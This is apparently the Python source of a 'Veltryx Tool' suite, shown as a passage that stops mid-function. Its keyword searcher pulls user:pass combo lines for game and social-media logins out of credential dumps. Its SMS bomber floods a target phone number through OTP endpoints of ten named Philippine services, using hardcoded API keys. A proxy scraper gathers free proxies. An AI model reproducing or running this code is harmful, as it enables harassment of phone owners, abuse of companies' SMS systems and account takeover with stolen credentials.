import os
import re
import sys
import time
import json
import csv
import random
import string
import logging
import requests
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import List, Tuple, Optional, Callable, Dict
from dataclasses import dataclass
from datetime import datetime

from rich.console import Console
from rich.prompt import Prompt, IntPrompt
from rich.panel import Panel
from rich.table import Table
from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeElapsedColumn
from rich.text import Text
from rich.theme import Theme
from rich.layout import Layout
from rich.live import Live
from rich import box
from rich.style import Style
from rich.align import Align
from rich.columns import Columns
from rich.rule import Rule

try:
    import pyfiglet
    HAS_PYFIGLET = True
except ImportError:
    HAS_PYFIGLET = False

try:
    from bs4 import BeautifulSoup
    HAS_BS4 = True
except ImportError:
    HAS_BS4 = False

try:
    import socks
    HAS_PYSOCKS = True
except ImportError:
    HAS_PYSOCKS = False

# ==================== GLOBAL SETUP ====================
custom_theme = Theme({
    "info": "dim cyan",
    "error": "bold red",
    "success": "bold green",
    "warning": "bold yellow",
    "prompt_file": "bold bright_green",
    "prompt_key": "bold bright_magenta",
    "menu_choice": "bold bright_blue",
    "highlight": "bold black on yellow",
    "title": "bold magenta",
    "service": "bold cyan",
    "stat": "bold white",
})

console = Console(theme=custom_theme)

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[logging.FileHandler('veltryx_tool.log'), logging.StreamHandler()]
)
logger = logging.getLogger(__name__)

# ==================== CONSTANTS ====================
KEYWORD_MENU = {
    "Games": {
        "Codm": [
            ("auth.garena.com", "auth.garena.com"),
            ("sso.garena.com", "sso.garena.com"),
            ("100082.connect.garena.com", "100082.connect.garena.com"),
            ("100072.connect.garena.com", "100072.connect.garena.com"),
            ("100054.connect.garena.com", "100054.connect.garena.com"),
            ("authgop.garena.com", "authgop.garena.com"),
            ("garena.com", "garena.com [all in one codm]")
        ],
        "Roblox": [("roblox.com", "roblox.com")],
        "Mlbb": [("mtacc", "mtacc")]
    },
    "Social Media": {
        "Capcut": [("capcut.com", "capcut.com")],
        "Facebook": [("facebook.com", "facebook.com")],
        "Tiktok": [("tiktok.com", "tiktok.com")]
    }
}

FIXED_USERNAME = "VeltryxProxies"
VALIDATION_TIMEOUT = 6
MAX_WORKERS = 100
MAX_LATENCY = 5.0

# ==================== HELPERS ====================
def clear_screen():
    """Clear the terminal screen."""
    console.clear()

def make_gradient_text(text: str, colors: List[str] = None) -> Text:
    """Create a Text object with a gradient color effect."""
    if colors is None:
        colors = ["cyan", "bright_cyan", "magenta", "bright_magenta", "blue", "bright_blue"]
    gradient_text = Text()
    lines = text.split('\n')
    for line_idx, line in enumerate(lines):
        for char_idx, char in enumerate(line):
            if char == ' ':
                gradient_text.append(char, style="white")
            else:
                color = colors[(line_idx + char_idx) % len(colors)]
                gradient_text.append(char, style=color)
        if line_idx < len(lines) - 1:
            gradient_text.append("\n")
    return gradient_text

def display_main_banner():
    """Display the main Veltryx Tool banner with gradient effect."""
    clear_screen()
    if HAS_PYFIGLET:
        try:
            banner = pyfiglet.figlet_format("VELTRYX TOOL", font="slant")
        except Exception:
            banner = None
    else:
        banner = None

    if not banner:
        banner = r"""
 __      __   _ _               
 \ \    / /  | | |              
  \ \  / /__ | | |_ _ __ _   _ 
   \ \/ / _ \| | __| '__| | | |
    \  /  __/ | |_| |  | |_| |
     \/ \___|_|\__|_|   \__, |
                         __/ |
                        |___/ 
  _____           _ 
 |_   _|__   ___ | |
   | |/ _ \ / _ \| |
   | | (_) | (_) | |
   |_|\___/ \___/|_|
"""

    logo_text = make_gradient_text(banner.strip())
    subtitle = Text("Multi-Tool Suite: Keyword Searcher, SMS Bomber, Proxy Generator, Mubi Checker, NGL Spammer", 
                    style="bold white", justify="center")
    logo_text.append("\n\n")
    logo_text.append(subtitle)

    console.print(Panel(
        logo_text,
        border_style="bright_cyan",
        box=box.DOUBLE_EDGE,
        padding=(2, 4),
        title="[bold bright_magenta]⚡ VELTRYX TOOL ⚡[/bold bright_magenta]",
        subtitle="[italic dim]by Veltryx[/italic dim]"
    ))
    console.print(Rule(style="bright_blue"))

def display_tool_banner(tool_name: str, subtitle: str = ""):
    """Display a banner for a specific tool with gradient effect."""
    clear_screen()
    if HAS_PYFIGLET:
        try:
            banner = pyfiglet.figlet_format(tool_name, font="slant")
        except Exception:
            banner = None
    else:
        banner = tool_name

    if not banner:
        banner = tool_name

    logo_text = make_gradient_text(banner.strip())
    if subtitle:
        sub = Text(subtitle, style="bold white", justify="center")
        logo_text.append("\n\n")
        logo_text.append(sub)

    console.print(Panel(
        logo_text,
        border_style="bright_cyan",
        box=box.ROUNDED,
        padding=(1, 3),
        title=f"[bold bright_magenta]{tool_name}[/bold bright_magenta]",
        subtitle="[italic dim]Veltryx Tool[/italic dim]"
    ))
    console.print(Rule(style="bright_blue"))

# ==================== KEYWORD SEARCHER ====================
class KeywordSearcher:
    def __init__(self):
        self.keywords = []
        self.lower_keywords = []
        self.keywords_display = ""

    def get_keywords_from_menu(self):
        while True:
            console.print(Panel.fit(
                "[bold white]SELECT KEYWORD SOURCE[/bold white]\n\n"
                "[bold cyan][1][/bold cyan] Games\n"
                "[bold cyan][2][/bold cyan] Social Media\n"
                "[bold cyan][3][/bold cyan] Custom Keyword\n"
                "[bold cyan][0][/bold cyan] Back to Main Menu",
                title="🔑 Keyword Selection", border_style="magenta", box=box.ROUNDED
            ))
            main_choice = Prompt.ask("[menu_choice]Select an option[/menu_choice]",
                                     choices=["0", "1", "2", "3"])

            if main_choice == "0":
                return None

            if main_choice == "3":
                keywords = []
                while not keywords:
                    raw = Prompt.ask("[prompt_key]Enter Keywords (comma separated)[/prompt_key]").strip()
                    keywords = [k.strip() for k in raw.split(',') if k.strip()]
                    if not keywords:
                        console.print("[error]Keywords cannot be empty![/error]")
                return keywords

            if main_choice == "1":
                category_name = "Games"
                category_options = {"1": "Codm", "2": "Roblox", "3": "Mlbb"}
                category_icon = "🎮"
            else:
                category_name = "Social Media"
                category_options = {"1": "Capcut", "2": "Facebook", "3": "Tiktok"}
                category_icon = "📱"

            sub_menu_lines = "\n".join(
                f"[bold cyan][{num}][/bold cyan] {name}" for num, name in category_options.items()
            )
            console.print(Panel.fit(
                f"[bold white]SELECT {category_name.upper()} PLATFORM[/bold white]\n\n"
                f"{sub_menu_lines}\n"
                f"[bold cyan][0][/bold cyan] Back",
                title=f"{category_icon} {category_name}", border_style="blue", box=box.ROUNDED
            ))
            sub_choice = Prompt.ask("[menu_choice]Select an option[/menu_choice]",
                                    choices=["0"] + list(category_options.keys()))
            if sub_choice == "0":
                continue

            sub_name = category_options[sub_choice]
            keywords_data = KEYWORD_MENU[category_name][sub_name]

            keyword_lines = "\n".join(
                f"[bold cyan][{i+1}][/bold cyan] {label}" for i, (value, label) in enumerate(keywords_data)
            )
            console.print(Panel.fit(
                f"[bold white]AVAILABLE KEYWORDS[/bold white]\n\n"
                f"{keyword_lines}\n\n"
                f"[bold cyan][all][/bold cyan] Select all\n"
                f"[bold cyan][0][/bold cyan] Back",
                title=f"🔑 {sub_name} Keywords", border_style="green", box=box.ROUNDED
            ))

            selection = Prompt.ask(
                "[menu_choice]Enter number(s) separated by comma, 'all', or 0 to go back[/menu_choice]"
            ).strip().lower()

            if selection == "0":
                continue
            elif selection == "all":
                selected_keywords = [value for value, _ in keywords_data]
            else:
                try:
                    nums = [int(x.strip()) for x in selection.split(',') if x.strip()]
                    selected_keywords = [
                        keywords_data[i-1][0] for i in nums if 1 <= i <= len(keywords_data)
                    ]
                except ValueError:
                    console.print("[error]Invalid input. Please enter numbers, 'all', or 0.[/error]")
                    continue

            if not selected_keywords:
                console.print("[error]No valid keywords selected. Try again.[/error]")
                continue

            return selected_keywords

    def run(self):
        display_tool_banner("Keyword Searcher", "Find and extract lines containing specific keywords.")
        file_path = Prompt.ask("[prompt_file]Enter File Path Name[/prompt_file]").strip().strip("\"'")
        if not os.path.isfile(file_path):
            console.print(Panel(f"[error]❌ ERROR: File '{file_path}' not found![/error]", border_style="red"))
            return

        keywords = self.get_keywords_from_menu()
        if keywords is None:
            return

        console.print(Panel.fit(
            f"[info]Selected keywords:[/info] [bold yellow]{', '.join(keywords)}[/bold yellow]",
            border_style="cyan", box=box.ROUNDED
        ))

        self.keywords = keywords
        self.lower_keywords = [k.lower() for k in keywords]
        self.keywords_display = ", ".join(keywords)

        save_file = Prompt.ask("[prompt_file]Enter save file name (e.g., results.txt)[/prompt_file]").strip()
        while not save_file:
            console.print("[error]File name cannot be empty![/error]")
            save_file = Prompt.ask("[prompt_file]Enter save file name[/prompt_file]").strip()

        console.print(Panel.fit(
            "[bold white]REMOVE URLs FROM MATCHING LINES?[/bold white]\n\n"
            "[bold cyan][1][/bold cyan] YES (Extract end combo)\n"
            "[bold cyan][2][/bold cyan] NO (Keep full line)",
            title="⚙️ Options", border_style="blue", box=box.ROUNDED
        ))
        url_choice = Prompt.ask("[menu_choice]Select option[/menu_choice]", choices=["1", "2"])
        remove_url = (url_choice == "1")

        match_count = 0
        written_count = 0
        display_rows = []
        MAX_DISPLAY = 100

        with console.status("[bold green]Searching and processing...[/bold green]", spinner="dots"):
            try:
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as file, \
                     open(save_file, 'w', encoding='utf-8') as out_file:

                    for line_num, line in enumerate(file, 1):
                        line_lower = line.lower()
                        if any(k in line_lower for k in self.lower_keywords):
                            match_count += 1
                            if remove_url:
                                result = re.search(r'([^:\s]+:[^:\s]+)$', line.strip())
                                if result:
                                    final_line = result.group(1)
                                else:
                                    continue
                            else:
                                final_line = line.rstrip('\n')

                            out_file.write(final_line + '\n')
                            written_count += 1
                            if written_count <= MAX_DISPLAY:
                                display_rows.append((str(line_num), final_line))

            except Exception as e:
                console.print(f"[error]❌ Error: {e}[/error]")
                return

        if written_count > 0:
            table = Table(
                title=f"🔍 Results for [bold yellow]'{self.keywords_display}'[/bold yellow]",
                show_header=True,
                header_style="bold cyan",
                border_style="bright_blue",
                box=box.SIMPLE_HEAVY
            )
            table.add_column("Line #", style="dim white", width=8, justify="right")
            table.add_column("File Content", style="white")

            for l_num, f_line in display_rows:
                text_obj = Text(f_line)
                text_obj.highlight_words(self.keywords, "highlight", case_sensitive=False)
                table.add_row(l_num, text_obj)

            if written_count > MAX_DISPLAY:
                table.add_row("...", Text(f"... plus {written_count - MAX_DISPLAY} more lines hidden ...", style="dim italic"))

            console.print(table)
            console.print(Panel.fit(
                f"[success]✅ Found {match_count} matches, saved {written_count} lines to {save_file}[/success]",
                border_style="green", box=box.ROUNDED
            ))
        else:
            if os.path.exists(save_file):
                os.remove(save_file)
            console.print(Panel.fit(
                "[warning]⚠️ No matches found. Nothing saved.[/warning]",
                border_style="yellow", box=box.ROUNDED
            ))

# ==================== SMS BOMBER ====================
@dataclass
class APIResponse:
    service_name: str
    success: bool
    status_code: Optional[int] = None
    error_message: Optional[str] = None

class SMSBomber:
    def __init__(self):
        self.user_usage = {}
        self.FINGERPRINT_VISITOR_ID = "TPt0yCuOFim3N3rzvrL1"
        self.FINGERPRINT_REQUEST_ID = "1757149666261.Rr1VvG"
        self.max_retries = 3
        self.retry_delay = 1
        self.total_requests = 0
        self.successful_requests = 0
        self.failed_requests = 0
        self.start_time = None
        self.number_to_send = ""
        self.formatted_num = ""

    def random_string(self, length: int) -> str:
        return ''.join(random.choice('abcdefghijklmnopqrstuvwxyz0123456789') for _ in range(length))

    def validate_phone_number(self, number: str) -> bool:
        return bool(re.match(r'^(09\d{9}|9\d{9})$', number))

    def format_phone_number(self, number: str) -> str:
        return number.replace('0', '+63', 1) if number.startswith('0') else f'+63{number}'

    def send_s5_request(self, formatted_num: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://api.s5.com/player/api/v1/otp/request'
            boundary = "----WebKitFormBoundary" + self.random_string(16)
            data = f'--{boundary}\r\nContent-Disposition: form-data; name="phone_number"\r\n\r\n{formatted_num}\r\n--{boundary}--\r\n'
            headers = {
                'content-type': f'multipart/form-data; boundary={boundary}',
                'x-public-api-key': 'd6a6d988-e73e-4402-8e52-6df554cbfb35',
                'user-agent': 'Mozilla/5.0 (Linux; Android 11; RMX2195)',
            }
            response = requests.post(url, data=data, headers=headers, timeout=10)
            return "S5.com", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "S5.com", False, None

    def send_xpress_request(self, formatted_num: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = "https://api.xpress.ph/v1/api/XpressUser/CreateUser/SendOtp"
            data = {
                "FirstName": "toshi", "LastName": "premium",
                "Email": f"toshi{int(time.time())}@gmail.com",
                "Phone": formatted_num,
                "Password": "ToshiPass123", "ConfirmPassword": "ToshiPass123",
                "RoleIds": [4], "Area": "manila", "City": "manila",
                "PostalCode": "1000", "Street": "toshi_street",
                "FingerprintVisitorId": self.FINGERPRINT_VISITOR_ID,
                "FingerprintRequestId": self.FINGERPRINT_REQUEST_ID,
            }
            headers = {"Content-Type": "application/json"}
            response = requests.post(url, json=data, headers=headers, timeout=10)
            return "Xpress PH", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "Xpress PH", False, None

    def send_abenson_request(self, number_to_send: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://api.mobile.abenson.com/api/public/membership/activate_otp'
            data = f'contact_no={number_to_send}&login_token=undefined'
            headers = {'Content-Type': 'application/x-www-form-urlencoded'}
            response = requests.post(url, data=data, headers=headers, timeout=10)
            return "Abenson", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "Abenson", False, None

    def send_excellente_request(self, number_to_send: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://api.excellenteralending.com/dllin/union/rehabilitation/dock'
            data = {"domain": number_to_send, "cat": "login", "previous": False, "financial": "efe35521e51f924efcad5d61d61072a9"}
            headers = {'Content-Type': 'application/json; charset=utf-8', 'x-package-name': 'com.support.excellenteralending'}
            response = requests.post(url, json=data, headers=headers, timeout=10)
            return "Excellente Lending", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "Excellente Lending", False, None

    def send_fortunepay_request(self, number_to_send: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://api.fortunepay.com.ph/customer/v2/api/public/service/customer/register'
            phone_clean = number_to_send.replace('0', '', 1) if number_to_send.startswith('0') else number_to_send
            data = {"deviceId": self.random_string(16), "deviceType": "GOOGLE_PLAY", "companyId": "4bf735e97269421a80b82359e7dc2288", "dialCode": "+63", "phoneNumber": phone_clean}
            headers = {'Content-Type': 'application/json', 'app-version': '4.3.5'}
            response = requests.post(url, json=data, headers=headers, timeout=10)
            return "FortunePay", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "FortunePay", False, None

    def send_wemove_request(self, number_to_send: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://api.wemove.com.ph/auth/users'
            phone_clean = number_to_send.replace('0', '', 1) if number_to_send.startswith('0') else number_to_send
            data = {"phone_country": "+63", "phone_no": phone_clean}
            headers = {'Content-Type': 'application/json'}
            response = requests.post(url, json=data, headers=headers, timeout=10)
            return "WeMove", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "WeMove", False, None

    def send_lbc_request(self, number_to_send: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://lbcconnect.lbcapps.com/lbcconnectAPISprint2BPSGC/AClientThree/processInitRegistrationVerification'
            data = {'verification_type': 'mobile', 'client_email': f'{self.random_string(8)}@gmail.com',
                    'client_contact_code': '+63',
                    'client_contact_no': number_to_send.replace('0', '', 1) if number_to_send.startswith('0') else number_to_send,
                    'app_platform': 'Android', 'device_name': 'rosemary_p_global'}
            headers = {'Content-Type': 'application/x-www-form-urlencoded'}
            response = requests.post(url, data=data, headers=headers, timeout=10)
            return "LBC", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "LBC", False, None

    def send_pickup_coffee_request(self, formatted_num: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://production.api.pickup-coffee.net/v2/customers/login'
            data = {"mobile_number": formatted_num, "login_method": "mobile_number"}
            headers = {'Content-Type': 'application/json'}
            response = requests.post(url, json=data, headers=headers, timeout=10)
            return "Pickup Coffee", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "Pickup Coffee", False, None

    def send_honeyloan_request(self, number_to_send: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://api.honeyloan.ph/api/client/registration/step-one'
            data = {"phone": number_to_send, "is_rights_block_accepted": 1}
            headers = {'Content-Type': 'application/json'}
            response = requests.post(url, json=data, headers=headers, timeout=10)
            return "HoneyLoan", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "HoneyLoan", False, None

    def send_komo_request(self, number_to_send: str) -> Tuple[str, bool, Optional[int]]:
        try:
            url = 'https://api.komo.ph/api/otp/v5/generate'
            data = {"mobile": number_to_send, "transactionType": 6}
            headers = {'Content-Type': 'application/json', 'Ocp-Apim-Subscription-Key': 'cfde6d29634f44d3b81053ffc6298cba'}
            response = requests.post(url, json=data, headers=headers, timeout=10)
            return "Komo", 200 <= response.status_code < 300, response.status_code
        except Exception:
            return "Komo", False, None

    def get_all_services(self) -> List[Callable]:
        return [
            lambda: self.send_s5_request(self.formatted_num),
            lambda: self.send_xpress_request(self.formatted_num),
            lambda: self.send_abenson_request(self.number_to_send),
            lambda: self.send_excellente_request(self.number_to_send),
            lambda: self.send_fortunepay_request(self.number_to_send),
            lambda: self.send_wemove_request(self.number_to_send),
            lambda: self.send_lbc_request(self.number_to_send),
            lambda: self.send_pickup_coffee_request(self.formatted_num),
            lambda: self.send_honeyloan_request(self.number_to_send),
            lambda: self.send_komo_request(self.number_to_send),
        ]

    def execute_bombing(self, number: str, total_requests: int):
        self.number_to_send = number
        self.formatted_num = self.format_phone_number(number)
        self.start_time = time.time()
        self.total_requests = 0
        self.successful_requests = 0
        self.failed_requests = 0

        all_services = self.get_all_services()

        progress = Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            BarColumn(),
            TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
            TimeElapsedColumn(),
        )
        task = progress.add_task("[cyan]Bombing...", total=total_requests)

        with Live(progress, console=console, refresh_per_second=10) as live:
            completed = 0
            with ThreadPoolExecutor(max_workers=8) as executor:
                while completed < total_requests:
                    futures = {}
                    for service_func in all_services:
                        if completed >= total_requests:
                            break
                        future = executor.submit(service_func)
                        futures[future] = completed
                        completed += 1

                    for future in as_completed(futures):
                        try:
                            service_name, success, status_code = future.result()
                            self.total_requests += 1
                            if success:
                                self.successful_requests += 1
                                log_msg = f"[green]✓[/green] {service_name} [dim]({status_code})[/dim]"
                            else:
                                self.failed_requests += 1
                                log_msg = f"[red]✗[/red] {service_name} [dim](failed)[/dim]"
                            live.console.print(log_msg)
                            progress.update(task, advance=1)
                        except Exception as e:
                            self.total_requests += 1
                            self.failed_requests += 1
                            live.console.print(f"[red]✗[/red] Unknown Service [dim]({e})[/dim]")
                            progress.update(task, advance=1)

                    if completed < total_requests:
                        time.sleep(random.uniform(0.3, 0.8))

        self.display_final_report()

    def display_final_report(self):
        elapsed = time.time() - self.start_time
        success_rate = (self.successful_requests / self.total_requests * 100) if self.total_requests > 0 else 0
        speed = self.total_requests / elapsed if elapsed > 0 else 0

        table = Table(title="📊 Mission Report", border_style="blue", box=box.SIMPLE_HEAVY)
        table.add_column("Metric", style="bold cyan")
        table.add_column("Value", style="bold white")

        table.add_row("Target Number", self.number_to_send)
        table.add_row("Successful", f"[green]{self.successful_requests}[/green]")
        table.add_row("Failed", f"[red]{self.failed_requests}[/red]")
        table.add_row("Total", str(self.total_requests))
        table.add_row("Success Rate", f"{success_rate:.1f}%")
        table.add_row("Speed", f"{speed:.1f} req/s")
        table.add_row("Duration", f"{elapsed:.1f}s")
        table.add_row("Rating", "EXCELLENT 🏆" if success_rate >= 80 else "GOOD 👍" if success_rate >= 60 else "FAIR 👌" if success_rate >= 40 else "POOR ⚠️")

        console.print(table)
        console.print(Panel.fit(
            f"[success]Mission complete![/success] [info]Total: {self.total_requests} | Success: {self.successful_requests} | Failed: {self.failed_requests}[/info]",
            border_style="green", box=box.ROUNDED
        ))

    def run(self):
        display_tool_banner("SMS Bomber", "Launch a multi-service SMS campaign.")
        number = Prompt.ask("[prompt_key]Enter target phone number[/prompt_key] (e.g., 09812345678)").strip()
        if not self.validate_phone_number(number):
            console.print("[error]❌ Invalid phone number format! Must start with 09 or 9 (10-11 digits).[/error]")
            return

        try:
            total_requests = int(Prompt.ask("[prompt_key]Enter number of requests[/prompt_key]").strip())
            if total_requests <= 0:
                console.print("[error]❌ Number must be positive![/error]")
                return
            if total_requests > 1000:
                confirm = Prompt.ask("[warning]⚠️ High volume! Continue? (y/n)[/warning]", choices=["y", "n"]).lower()
                if confirm != 'y':
                    console.print("[warning]Operation cancelled.[/warning]")
                    return
        except ValueError:
            console.print("[error]❌ Invalid number![/error]")
            return

        console.print(Panel.fit(
            f"[bold]Target:[/bold] [cyan]{number}[/cyan]\n"
            f"[bold]Requests:[/bold] [cyan]{total_requests}[/cyan]\n"
            f"[bold]Services:[/bold] [cyan]10[/cyan]\n"
            f"[bold]Retries:[/bold] [cyan]{self.max_retries}[/cyan]",
            title="🚀 Mission Confirmation", border_style="yellow", box=box.ROUNDED
        ))
        confirm = Prompt.ask("[menu_choice]Launch? (y/n)[/menu_choice]", choices=["y", "n"]).lower()
        if confirm != 'y':
            console.print("[warning]Mission aborted.[/warning]")
            return

        self.execute_bombing(number, total_requests)

# ==================== PROXY GENERATOR ====================
class ProxyGenerator:
    def __init__(self):
        pass

    def fetch_page(self, url: str, timeout: int = 10, retries: int = 2) -> Optional[str]:
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                          "Chrome/122.0.0.0 Safari/537.36"
        }
        for attempt in range(retries + 1):
            try:
                resp = requests.get(url, headers=headers, timeout=timeout)
                resp.raise_for_status()
                return resp.text
            except requests.RequestException:
                if attempt < retries:
                    time.sleep(0.5 * (attempt + 1))
        return None

    def parse_table_proxies(self, html: str, protocol: str = "http") -> List[Dict]:
        if not HAS_BS4:
            return []
        proxies = []
        soup = BeautifulSoup(html, "html.parser")
        table = soup.find("table", id="proxylisttable")
        if not table:
            return proxies
        tbody = table.find("tbody")
        if not tbody:
            return proxies
        for row in tbody.find_all("tr"):
            cols = row.find_all("td")
            if len(cols) >= 2:
                ip = cols[0].text.strip()
                port = cols[1].text.strip()
                if ip and port:
                    proxies.append({"ip": ip, "port": port, "protocol": protocol})
        return proxies

    def scrape_free_proxy_list(self) -> List[Dict]:
        html = self.fetch_page("https://free-proxy-list.net/")
        return self.parse_table_proxies(html) if html else []

    def scrape_sslproxies(self) -> List[Dict]:
        html = self.fetch_page("https://www.sslproxies.org/")
        return self.parse_table_proxies(html) if html else []

    def scrape_usproxy(self) -> List[Dict]:
        html = self.fetch_page("https://www.us-proxy.org/")
        return self.parse_table_proxies(html) if html else []

    def scrape_socks_proxy_net(self) -> List[Dict]:
        html = self.fetch_page("https://www.socks-proxy.net/")
        return self.parse_table_proxies(html, protocol="socks5") if html else []

    def scrape_proxyscrape_http(self) -> List[Dict]:
        url = (
            "https://api.proxyscrape.com/v2/?request=displayproxies"
            "&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all"
        )
        html = self.fetch_page(url)
        proxies = []
        if html:
            for line in html.strip().splitlines():
                parts = line.strip().split(":")
                if len(parts) >= 2:
                    proxies.append({"ip": parts[0], "port": parts[1], "protocol": "http"})
        return proxies

    def scrape_proxyscrape_socks5(self) -> List[Dict]:
        url = (
            "https://api.proxyscrape.com/v2/?request=displayproxies"
            "&protocol=socks5&timeout=10000&country=all"
        )
        html = self.fetch_page(url)
        proxies = []
        if html:
            for line in html.strip().splitlines():
                parts = line.strip().split(":")
                if len(parts) >= 2:
                    proxies.append({"ip": parts[0], "port": parts[1], "protocol": "socks5"})
        return proxies

    # ===== NEW: Proxyscrape v4 endpoints =====
    def scrape_proxyscrape_v4_http(self) -> List[Dict]:
        url = "https://api.proxyscrape.com/v4/free-proxy-list/get?request=display_proxies&proxy_format=ipport&format=text"
        html = self.fetch_page(url)
        proxies = []
        if html:
            for line in html.strip().splitlines():
                parts = line.strip().split(":")
                if len(parts) >= 2:
                    proxies.append({"ip": parts[0], "port": parts[1], "protocol": "http"})
        return proxies

    def scrape_proxyscrape_v4_socks5(self) -> List[Dict]:
        url = "https://api.proxyscrape.com/v4/free-proxy-list/get?request=display_proxies&proxy_format=ipport&format=text&protocol=socks5"
        html = self.fetch_page(url)
        proxies = []
        if html:
            for line in html.strip().splitlines():
                parts = line.strip().split(":")
                if len(parts) >= 2:
                    proxies.append({"ip": parts[0], "port": parts[1], "protocol": "socks5"})
        return proxies

    def scrape_github_gist(self) -> List[Dict]:
        gist_urls = [
            "https://gist.githubusercontent.com/mertguvencli/8f6a118dee7a8a19fc68f2f52be0e5fa/raw/6aadbb9bae304fc6ff978ab7f09c77f011069ac6/proxy.txt",
            "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/proxy.txt",
            "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
            "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/all/data.txt",
            "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
            "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/https.txt",
            "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
            "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
            "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/all.txt",
            "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
            "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/https.txt",
            "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
            "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
            "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/all.txt",
            "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/http/http.txt",
            "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/https/https.txt",
            "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks4/socks4.txt",
            "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks5/socks5.txt",
            "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/proxy.txt",
            "https://raw.githubusercontent.com/iplocate/free-proxy-list/main/all.txt",
            "https://raw.githubusercontent.com/iplocate/free-proxy-list/main/http.txt",
            "https://raw.githubusercontent.com/iplocate/free-proxy-list/main/https.txt",
            "https://raw.githubusercontent.com/iplocate/free-proxy-list/main/socks4.txt",
            "https://raw.githubusercontent.com/iplocate/free-proxy-list/main/socks5.txt",
            "https://raw.githubusercontent.com/databay-labs/free-proxy-list/master/http.txt",
            "https://raw.githubusercontent.com/databay-labs/free-proxy-list/master/socks4.txt",
            "https://raw.githubusercontent.com/databay-labs/free-proxy-list/master/socks5.txt",
            "https://raw.githubusercontent.com/ClearProxy/checked-proxy-list/main/proxies/all.txt",
            "https://raw.githubusercontent.com/ClearProxy/checked-proxy-list/main/proxies/http.txt",
            "https://raw.githubusercontent.com/VPSLabCloud/VPSLab-Free-Proxy-List/main/all.txt",
            "https://raw.githubusercontent.com/VPSLabCloud/VPSLab-Free-Proxy-List/main/http.txt",
            "https://raw.githubusercontent.com/VPSLabCloud/VPSLab-Free-Proxy-List/main/https.txt",
            "https://raw.githubusercontent.com/VPSLabCloud/VPSLab-Free-Proxy-List/main/socks4.txt",
            "https://raw.githubusercontent.com/VPSLabCloud/VPSLab-Free-Proxy-List/main/socks5.txt",
        ]
        proxies = []
        for url in gist_urls:
            text = self.fetch_page(url)
            if not text:
                continue
            for line in text.strip().splitlines():
                line = line.strip()
                if ":" not in line or line.startswith("#"):
                    continue
                parts = line.split(":")
                if len(parts) >= 2:
                    ip, port = parts[0], parts[1]
                    if port in ["1080", "1081", "4145", "9050"]:
                        protocol = "socks5"
                    else:
                        protocol = "http"
                    proxies.append({"ip": ip, "port": port, "protocol": protocol})
        return proxies

    def scrape_pubproxy(self) -> List[Dict]:
        url = "https://pubproxy.com/api/proxy?limit=50&format=text&http=true"
        html = self.fetch_page(url)
        proxies = []
        if html:
            for line in html.strip().splitlines():
                parts = line.strip().split(":")
                if len(parts) >= 2:
                    proxies.append({"ip": parts[0], "port": parts[1], "protocol": "http"})
        return proxies

    def scrape_geonode(self, protocol: str = "http") -> List[Dict]:
        url = (
            "https://proxylist.geonode.com/api/proxy-list?"
            "anonymityLevel=elite&protocols=http&speed=medium&"
            "page=1&limit=500&sort_by=responseTime&sort_type=asc&google=true"
        )
        text = self.fetch_page(url)
        proxies = []
        if text:
            try:
                data = json.loads(text)
                for item in data.get("data", []):
                    ip = item.get("ip")
                    port = str(item.get("port"))
                    if ip and port:
                        protocols = item.get("protocols", ["http"])
                        if protocol == "socks5" and "socks5" in protocols:
                            proto = "socks5"
                        elif protocol == "http" and "http" in protocols:
                            proto = "http"
                        else:
                            continue
                        proxies.append({"ip": ip, "port": port, "protocol": proto})
            except json.JSONDecodeError:
                pass
        return proxies

    def scrape_iplocate(self) -> List[Dict]:
        url = "https://raw.githubusercontent.com/iplocate/free-proxy-list/refs/heads/main/all-proxies.txt"
        text = self.fetch_page(url)
        proxies = []
        if text:
            pattern = re.compile(r"URL:(?P<proto>\w+)://(?P<ip>[\d\.]+):(?P<port>\d+)")
            for line in text.splitlines():
                match = pattern.search(line)
                if match:
                    proto = match.group("proto")
                    if proto in ("socks5", "socks4"):
